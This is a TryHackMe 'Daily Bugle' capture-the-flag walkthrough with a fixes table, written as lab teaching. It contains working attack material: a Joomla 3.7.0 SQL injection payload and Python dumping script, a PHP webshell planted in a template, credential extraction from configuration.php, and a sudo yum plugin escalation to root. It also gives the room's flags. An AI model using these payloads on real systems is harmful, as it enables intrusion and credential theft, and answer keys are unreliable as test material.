# TryHackMe: Daily Bugle — Walkthrough

- **Room:** Daily Bugle (Premium)
- **Solved:** 2026-12-31
- **Target:** 10.144.176.134 (the IP changes with each deployment)
- **Attack box:** Kali on WSL, over the TryHackMe VPN
- **Skills:** Joomla enumeration, SQL injection, hash cracking, password reuse, `yum` privilege escalation

## Answers

| Question | Answer |
|---|---|
| Who robbed the bank? | `spiderman` |
| What is the Joomla version? | `3.7.0` |
| What is Jonah's cracked password? | `spiderman123` |
| User flag | `27a260fe3cba712cfdedb1c86d80442e` |
| Root flag | `eec3d53292b1821868266858d7fa6f79` |

## Attack chain

Joomla 3.7.0 SQLi (CVE-2017-8917) → bcrypt hash cracked → Joomla admin → webshell in an unused template → database password in `configuration.php` → same password on SSH → `sudo yum` plugin → root

## 1. Recon

I started with a scan of every port so I wouldn't miss anything beyond the web server.

```bash
nmap -sC -sV -p- --min-rate 2000 -oN bugle.nmap 10.144.176.134
```

```text
22/tcp   open  ssh     OpenSSH 7.4 (protocol 2.0)
80/tcp   open  http    Apache httpd 2.4.6 ((CentOS) PHP/5.6.40)
|_http-generator: Joomla! - Open Source Content Management
3306/tcp open  mysql   MariaDB 10.3.23 or earlier (unauthorized)
```

Three things stood out:

- Port 80 was running Joomla, which matched the room description.
- MariaDB was listening but refused my host, so I would have to reach the database through the web app.
- The server was CentOS, which uses `yum`. That fit the room's privilege escalation hint.

The front page answered the first question. I pulled the headline with `curl`:

```bash
curl -s http://10.144.176.134/ | grep -iE 'rob|bank'
```

The article was titled "Spider-Man robs bank!", so the answer was **spiderman**.

## 2. Finding the Joomla version

I needed the exact version because it decides which exploits apply. Joomla ships a manifest file that is often readable without logging in, so I checked it first.

```bash
curl -s http://10.144.176.134/administrator/manifests/files/joomla.xml | grep -i '<version>'
```

```text
<version>3.7.0</version>
```

Joomla **3.7.0** is vulnerable to CVE-2017-8917, an unauthenticated SQL injection in the `com_fields` component. The `list[fullordering]` parameter goes into the query's `ORDER BY` clause without proper validation.

## 3. Confirming the SQL injection

Before writing any tooling, I wanted proof that the target was injectable. I used `updatexml()` with an invalid XPath, which makes the database print my query's result inside an error message.

```bash
curl -s -G 'http://10.144.176.134/index.php' -d 'option=com_fields' -d 'view=fields' -d 'layout=modal' --data-urlencode 'list[fullordering]=updatexml(1,concat(0x7e,version(),0x7e),1)' | grep -i 'xpath'
```

```text
Error: 500 XPATH syntax error: '~5.5.64-MariaDB~'
```

The database version came back in the error, so the injection worked.

## 4. Dumping the users table with Python

The room suggested a Python script instead of SQLMap, so I went that way. Two details shaped the script:

- XPATH errors are cut off at about 32 characters, so it reads each value in 30-character chunks.
- Quotes could be escaped by Joomla, so it passes the string `%_users` as hex.

```python
import re, html, sys, requests

URL = f"http://{sys.argv[1]}/index.php"

def leak(query):
    out, pos = "", 1
    while True:
        payload = f"updatexml(1,concat(0x7e,substr(({query}),{pos},30),0x7e),1)"
        r = requests.get(URL, timeout=20, params={
            "option": "com_fields", "view": "fields", "layout": "modal",
            "list[fullordering]": payload})
        m = re.search(r"XPATH syntax error: '~(.*?)~'", html.unescape(r.text), re.S)
        if not m or not m.group(1):
            return out
        out += m.group(1)
        pos += 30

# 0x255f7573657273 = '%_users' (hex avoids quotes)
table = leak("select table_name from information_schema.tables "
             "where table_schema=database() and table_name like 0x255f7573657273 limit 0,1")
print("[+] table:", table)
if not table:
    sys.exit("[-] no users table found")

n = 0
while True:
    row = leak(f"select concat_ws(0x3a,id,username,email,password) from {table} limit {n},1")
    if not row:
        break
    print("[+]", row)
    n += 1
```

```bash
python3 joomsqli.py 10.144.176.134
```

```text
[+] table: #__users
[+] 811:jonah:jonah@tryhackme.com:$2y$10$0veO/JSFh4389Lluc4Xya.dfy2MF.bZhz0jVMw.V.d3p12kBtZutm
```

The table came back as `#__users`, which is Joomla's placeholder for its table prefix. Joomla swaps the real prefix back in when it runs a query, so the name worked as it was.

## 5. Cracking Jonah's hash

The `$2y$10$` prefix told me this was bcrypt at cost 10. Bcrypt is slow to attack, so I went with a wordlist rather than brute force. I put the hash in single quotes to stop the shell from expanding the `$` parts.

```bash
echo '$2y$10$0veO/JSFh4389Lluc4Xya.dfy2MF.bZhz0jVMw.V.d3p12kBtZutm' > jonah.hash
john --format=bcrypt --wordlist=/usr/share/wordlists/rockyou.txt jonah.hash
```

```text
spiderman123     (?)
1g 0:00:06:32 DONE
```

It cracked in about six and a half minutes: **spiderman123**.

## 6. Joomla admin to code execution

I logged in at `/administrator/` as `jonah`. The account could edit template files, and those files are PHP, so that was my route to running commands on the server.

I chose the `beez3` template because the live site wasn't using it, so my edit wouldn't break the visible pages. Under **Extensions → Templates → Templates → Beez3 Details and Files**, I opened `error.php` and added this as the first line:

```php
<?php if(isset($_REQUEST['c'])){system($_REQUEST['c']);die();} ?>
```

It had to go above the existing code because Joomla template files normally exit when they are requested directly. I saved it and tested it:

```bash
curl -s 'http://10.144.176.134/templates/beez3/error.php?c=id'
```

```text
uid=48(apache) gid=48(apache) groups=48(apache)
```

## 7. From apache to jjameson

The usual next step is a reverse shell, but I checked for credentials first. Joomla keeps its database password in plain text in `configuration.php`, and passwords are often reused. I read the file and listed the home directories in one request.

```bash
curl -s -G 'http://10.144.176.134/templates/beez3/error.php' --data-urlencode "c=grep -E 'user|password|db ' /var/www/html/configuration.php; ls -la /home"
```

```text
public $user = 'root';
public $password = 'nv5uz9r3ZEDzVjNu';
public $db = 'joomla';

drwx------.  2 jjameson jjameson  99 Dec 15  2019 jjameson
```

There was one password and one home user, so I tried them together over SSH.

```bash
ssh jjameson@10.144.176.134
```

The password worked. That gave me a stable shell and meant I never needed the reverse shell. I grabbed the user flag and checked my sudo rights:

```bash
cat ~/user.txt; sudo -l
```

```text
27a260fe3cba712cfdedb1c86d80442e

User jjameson may run the following commands on dailybugle:
    (ALL) NOPASSWD: /usr/bin/yum
```

## 8. Root through yum

`jjameson` could run `yum` as root without a password. `yum` supports Python plugins, and its `-c` option accepts any config file. That meant I could point it at my own plugin folder and have root run my code.

I created a config file, a plugin config and a plugin that starts a shell as soon as it loads:

```bash
TF=$(mktemp -d)
cat > $TF/x << EOF
[main]
plugins=1
pluginpath=$TF
pluginconfpath=$TF
EOF
cat > $TF/y.conf << EOF
[main]
enabled=1
EOF
cat > $TF/y.py << EOF
import os
import yum
from yum.plugins import PluginYumExit, TYPE_CORE, TYPE_INTERACTIVE
requires_api_version='2.1'
def init_hook(conduit):
  os.execl('/bin/sh','/bin/sh')
EOF
sudo yum -c $TF/x --enableplugin=y
```

That dropped me into a root shell, where I read the last flag:

```bash
id; cat /root/root.txt
```

```text
uid=0(root) gid=0(root) groups=0(root)
eec3d53292b1821868266858d7fa6f79
```

## How to fix it

| Weakness | Fix |
|---|---|
| Joomla 3.7.0 SQL injection (CVE-2017-8917) | Upgrade Joomla; 3.7.1 patched this flaw, and a currently supported release is better |
| Database errors shown to visitors | Turn off detailed error output in production |
| Weak admin password found in rockyou | Use long, unique passwords and multi-factor authentication for admins |
| Template files editable from the admin panel | Make template files read-only to the web server user |
| Joomla connects to the database as `root` | Use a dedicated account limited to the Joomla database |
| Database password reused for an SSH login | Use a different password for each account, and SSH keys for logins |
| Passwordless `sudo yum` | Remove the rule; `yum` with user-controlled options is equal to full root |

## Takeaways

- **Find the exact version first.** One readable XML file pointed straight to the right exploit.
- **Check config files before chasing a reverse shell.** The database password led to a better shell than a callback would have.
- **Package managers in sudo are root access.** Anything that loads plugins or runs scripts can start a shell.
